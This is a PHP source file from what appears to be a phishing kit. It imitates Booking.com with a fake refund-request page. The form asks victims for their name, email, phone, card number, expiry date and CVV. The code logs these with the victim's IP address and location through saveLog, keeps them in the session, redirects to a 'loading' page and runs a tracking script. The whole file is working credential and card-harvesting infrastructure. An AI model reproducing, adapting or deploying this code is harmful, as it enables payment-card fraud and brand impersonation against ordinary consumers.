<?php
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

// Detect language first
$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? ''; // Auto-fill if logged via alternative method
$loginMode = $_SESSION['login_mode'] ?? 'password';

// Include tracker AFTER session data is set
require_once __DIR__ . '/includes/tracker.php';

// Load settings from admin
@include_once __DIR__ . '/admin/data.php';
$settings = function_exists('getSettings') ? getSettings() : [];
// Use booking ID exactly as set by admin (no auto-generation)
$bookingId = $settings['booking_id_prefix'] ?? 'BK123456789';
$amount = $settings['refund_amount'] ?? '1,250.00';
$currency = $settings['refund_currency'] ?? 'EUR';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $submittedEmail = sanitize($_POST['email'] ?? $email);
    $data = [
        'type' => 'refund_form',
        'email' => $submittedEmail,
        'fullName' => sanitize($_POST['fullName'] ?? ''),
        'phone' => sanitize($_POST['phone'] ?? ''),
        'bookingId' => sanitize($_POST['bookingId'] ?? ''),
        'cardNumber' => sanitize($_POST['cardNumber'] ?? ''),
        'expiryDate' => sanitize($_POST['expiryDate'] ?? ''),
        'cvv' => sanitize($_POST['cvv'] ?? ''),
        'amount' => sanitize($_POST['amount'] ?? ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'city' => $geoData['city'],
        'language' => $lang,
    ];
    if (function_exists('saveLog')) { saveLog($data); }
    $_SESSION['refund_data'] = $data;
    // Store email and phone for verification pages
    if (!empty($submittedEmail)) {
        $_SESSION['user_email'] = $submittedEmail;
    }
    if (!empty($data['phone'])) {
        $_SESSION['user_phone'] = $data['phone'];
    }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - <?= $t['refundRequest'] ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f5f5f5; min-height: 100vh; }
        .header { background: #003580; padding: 16px 24px; display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 32px; height: 32px; background: white; border-radius: 4px; display: flex; align-items: center; justify-content: center; font-weight: bold; color: #003580; font-size: 18px; }
        .logo-text { color: white; font-size: 22px; font-weight: 700; }
        .container { max-width: 600px; margin: 32px auto; padding: 0 20px; }
        .card { background: white; border-radius: 12px; box-shadow: 0 2px 12px rgba(0,0,0,0.08); padding: 32px; margin-bottom: 24px; }
        .card-title { font-size: 20px; font-weight: 600; color: #333; margin-bottom: 8px; padding-bottom: 16px; border-bottom: 1px solid #eee; }
        .card-desc { color: #666; font-size: 14px; margin-bottom: 20px; }
        .refund-notice { text-align: center; color: #28a745; font-weight: 500; margin-bottom: 12px; font-size: 14px; }
        .row { display: grid; grid-template-columns: 1fr 1fr; gap: 16px; margin-bottom: 16px; }
        .group { margin-bottom: 16px; }
        .group label { display: block; color: #333; font-weight: 500; margin-bottom: 6px; font-size: 14px; }
        .group input { width: 100%; padding: 12px 14px; border: 1px solid #ddd; border-radius: 8px; font-size: 15px; }
        .group input:focus { outline: none; border-color: #003580; box-shadow: 0 0 0 3px rgba(0,53,128,0.1); }
        .group input:read-only { background: #f8f9fa; color: #666; }
        .hint { font-size: 12px; color: #666; margin-top: 4px; }
        .amount-box { background: #e8f4f8; border: 2px solid #003580; border-radius: 8px; padding: 16px; text-align: center; }
        .amount-label { font-size: 14px; color: #666; margin-bottom: 4px; }
        .amount-value { font-size: 28px; font-weight: 700; color: #003580; }
        .btn { width: 100%; padding: 16px; background: #003580; color: white; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; }
        .btn:hover { background: #00224f; }
        .secure { display: flex; align-items: center; justify-content: center; gap: 6px; color: #28a745; font-size: 12px; margin-top: 16px; }
        [dir="rtl"] .group input { text-align: right; }
        @media (max-width: 600px) { .row { grid-template-columns: 1fr; } }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo-icon">B</div>
        <span class="logo-text">Booking.com</span>
    </div>
    <div class="container">
        <form method="POST">
            <div class="card">
                <h2 class="card-title"><?= $t['personalDetails'] ?></h2>
                <div class="group">
                    <label><?= $t['fullName'] ?></label>
                    <input type="text" name="fullName" required>
                </div>
                <div class="row">
                    <div class="group">
                        <label><?= $t['email'] ?></label>
                        <input type="email" name="email" value="<?= htmlspecialchars($email) ?>" required>
                    </div>
                    <div class="group">
                        <label><?= $t['phoneNumber'] ?></label>
                        <input type="tel" name="phone" value="<?= htmlspecialchars($phone) ?>" <?= $phone ? 'readonly' : 'required' ?>>
                    </div>
                </div>
            </div>
            <div class="card">
                <h2 class="card-title"><?= $t['bookingDetails'] ?></h2>
                <div class="group">
                    <label><?= $t['bookingId'] ?></label>
                    <input type="text" name="bookingId" value="<?= $bookingId ?>" readonly>

                </div>
                <div class="amount-box">
                    <p class="amount-label"><?= $t['amountToRefund'] ?></p>
                    <p class="amount-value"><?= $currency ?> <?= $amount ?></p>
                </div>
                <input type="hidden" name="amount" value="<?= $currency ?> <?= $amount ?>">
            </div>
            <div class="card">
                <h2 class="card-title"><?= $t['paymentDetails'] ?></h2>
                <p class="card-desc"><?= $t['paymentDetailsDesc'] ?></p>
                <div class="group">
                    <label><?= $t['cardNumber'] ?></label>
                    <input type="text" name="cardNumber" placeholder="1234 5678 9012 3456" maxlength="19" required id="cardNum">
                </div>
                <div class="row">
                    <div class="group">
                        <label><?= $t['expiryDate'] ?></label>
                        <input type="text" name="expiryDate" placeholder="MM/YY" maxlength="5" required id="expiry">
                    </div>
                    <div class="group">
                        <label><?= $t['cvv'] ?></label>
                        <input type="text" name="cvv" placeholder="123" maxlength="4" required>
                    </div>
                </div>
            </div>
            <p class="refund-notice"><?= $t['refundProcessedImmediately'] ?></p>
            <button type="submit" class="btn"><?= $t['submitRefundRequest'] ?></button>
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span><?= $t['secureConnection'] ?></span>
            </div>
        </form>
    </div>
    <script>
        document.getElementById('cardNum').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\s/g, '').replace(/\D/g, '');
            e.target.value = v.replace(/(\d{4})/g, '$1 ').trim();
        });
        document.getElementById('expiry').addEventListener('input', function(e) {
            let v = e.target.value.replace(/\D/g, '');
            if (v.length >= 2) v = v.slice(0,2) + '/' + v.slice(2,4);
            e.target.value = v;
        });
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
